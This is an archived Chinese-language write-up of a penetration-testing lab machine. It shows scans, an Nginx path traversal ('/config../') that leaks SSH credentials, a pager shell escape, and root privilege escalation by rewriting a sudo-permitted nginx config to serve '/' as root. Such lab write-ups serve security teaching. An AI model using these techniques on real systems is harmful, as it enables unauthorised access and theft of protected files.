---
title: Config[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Config
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: Nginx路径穿越漏洞获取SSH凭据，利用sudo权限修改Nginx配置文件提权读取root flag。
license: 版权归原作者所有
content_hash: sha256:766fa25eb8f134aab2450674c4c7d83c0dfeeb34cc42cb53d101a442e4977fbd
---

> **原文标题**：Config[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Config>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.1.17    08:00:27:c2:13:f5       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.1.17
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-08 14:04 CST
4Nmap scan report for 192.168.1.17
5Host is up (0.00025s latency).
6Not shown: 998 closed tcp ports (reset)
7PORT   STATE SERVICE VERSION
822/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp open  http    nginx 1.18.0
14|_http-server-header: nginx/1.18.0
15|_http-title: ConfigMaster - \xE6\x99\xBA\xE8\x83\xBD\xE8\xBF\x90\xE7\xBB\xB4\xE9\x85\x8D\xE7\xBD\xAE\xE7\xAE\xA1\xE7\x90\x86\xE5\xB9\xB3\xE5\x8F\xB0
16MAC Address: 08:00:27:C2:13:F5 (Oracle VirtualBox virtual NIC)
17Device type: general purpose
18Running: Linux 4.X|5.X
19OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
20OS details: Linux 4.15 - 5.8
21Network Distance: 1 hop
22Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
23
24TRACEROUTE
25HOP RTT     ADDRESS
261   0.25 ms 192.168.1.17
27
28OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
29Nmap done: 1 IP address (1 host up) scanned in 7.96 seconds
```

# 目录扫描

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.1.17
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              php,php3,bak,gz,shtml,txt,html,bk,zip,tar
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/index.html           (Status: 200) [Size: 21720]
19/config               (Status: 301) [Size: 169] [--> http://192.168.1.17/config/]
20Progress: 2426160 / 2426171 (100.00%)
21===============================================================
22Finished
23===============================================================
```

扫出来 config 目录，接着扫 /config

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP/config -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.1.17/config
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              php,html,bk,bak,zip,tar,shtml,php3,txt,gz
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/index.html           (Status: 200) [Size: 21720]
19Progress: 2426160 / 2426171 (100.00%)
20===============================================================
21Finished
22===============================================================
```

下载下来diff一下

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl http://$IP/index.html > index.html
3  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
4                                 Dload  Upload   Total   Spent    Left  Speed
5100 21720  100 21720    0     0  20.1M      0 --:--:-- --:--:-- --:--:-- 20.7M
6
7┌──(root㉿kali)-[~]
8└─# curl http://$IP/config/index.html > config_index.html
9  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
10                                 Dload  Upload   Total   Spent    Left  Speed
11100 21720  100 21720    0     0  15.4M      0 --:--:-- --:--:-- --:--:-- 20.7M
12
13┌──(root㉿kali)-[~]
14└─# diff index.html config_index.html
15
```

没区别

参考文章[Vulhub-POC/Nginx 配置错误漏洞.md at master · lg996/Vulhub-POC](https://github.com/lg996/Vulhub-POC/blob/master/Nginx%20%E9%85%8D%E7%BD%AE%E9%94%99%E8%AF%AF%E6%BC%8F%E6%B4%9E.md)，可能存在路径穿越

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl http://$IP/config../
3<html>
4<head><title>403 Forbidden</title></head>
5<body>
6<center><h1>403 Forbidden</h1></center>
7<hr><center>nginx/1.18.0</center>
8</body>
9</html>
```

报 403 了，确实存在路径穿越，接着扫目录

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP/config../ -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.1.17/config../
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              php3,txt,html,bk,bak,shtml,zip,tar,gz,php
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/html                 (Status: 301) [Size: 169] [--> http://192.168.1.17/config../html/]
19/config.txt           (Status: 200) [Size: 41]
20Progress: 2426160 / 2426171 (100.00%)
21===============================================================
22Finished
23===============================================================
24
25┌──(root㉿kali)-[~]
26└─# curl http://$IP/config../config.txt
27SSH Credentials: mikannse/mikannsebyebye
```

拿到 SSH 的账号密码

text

```
1==================================
2|    !!! WARNING !!!             |
3|  Unauthorized access prohibited|
4|  This system is monitored      |
5==================================
6/home/mikannse/banner.txt (END)
```

输入 `!bash` 拿到 shell

cmd

```cmd
1mikannse@Config:~$ ls -a
2.  ..  banner.txt  .bash_history  .bash_logout  .bashrc  .lesshst  mikannse.conf  .profile  user.txt
3mikannse@Config:~$ cat user.txt
4flag{user-530773d6-5951-11f0-89d9-836ccaf94d6b}
```

# 提权

列出当前用户允许通过 sudo 执行的命令

cmd

```cmd
1mikannse@Config:~$ sudo -l
2Matching Defaults entries for mikannse on Config:
3    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
4
5User mikannse may run the following commands on Config:
6    (root) NOPASSWD: /usr/sbin/nginx -c /home/mikannse/mikannse.conf
```

发现可以以 root 身份无需密码执行 `/usr/sbin/nginx -c /home/mikannse/mikannse.conf`，这意味着可以通过创建或修改 `/home/mikannse/mikannse.conf` 文件利用 Nginx 配置中的功能来提权

cmd

```cmd
1mikannse@Config:~$ cat mikannse.conf
2user mikannse;
3worker_processes auto;
4pid /run/nginx.pid;
5
6events {
7    worker_connections 1024;
8}
9
10http {
11    default_type  application/octet-stream;
12    sendfile      on;
13    keepalive_timeout  65;
14
15    server {
16        listen       8080;
17        server_name  Config;
18        root         /tmp;
19
20        location / {
21            autoindex on;
22            try_files $uri $uri/ =404;
23        }
24
25        access_log  /var/log/nginx/mikannse_access.log;
26        error_log   /var/log/nginx/mikannse_error.log;
27    }
28}
```

修改配置文件，把 `user mikannse;` 改为 `user root;` ，把 `root /tmp;` 改为 `root /;`

执行 `sudo /usr/sbin/nginx -c /home/mikannse/mikannse.conf`，然后访问 <http://192.168.1.17:8080/root> 就可以看到 flag 文件了

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl http://192.168.1.17:8080/root/root.txt
3flag{root-bf116e68-5953-11f0-b06c-63e27ce93d04}
```
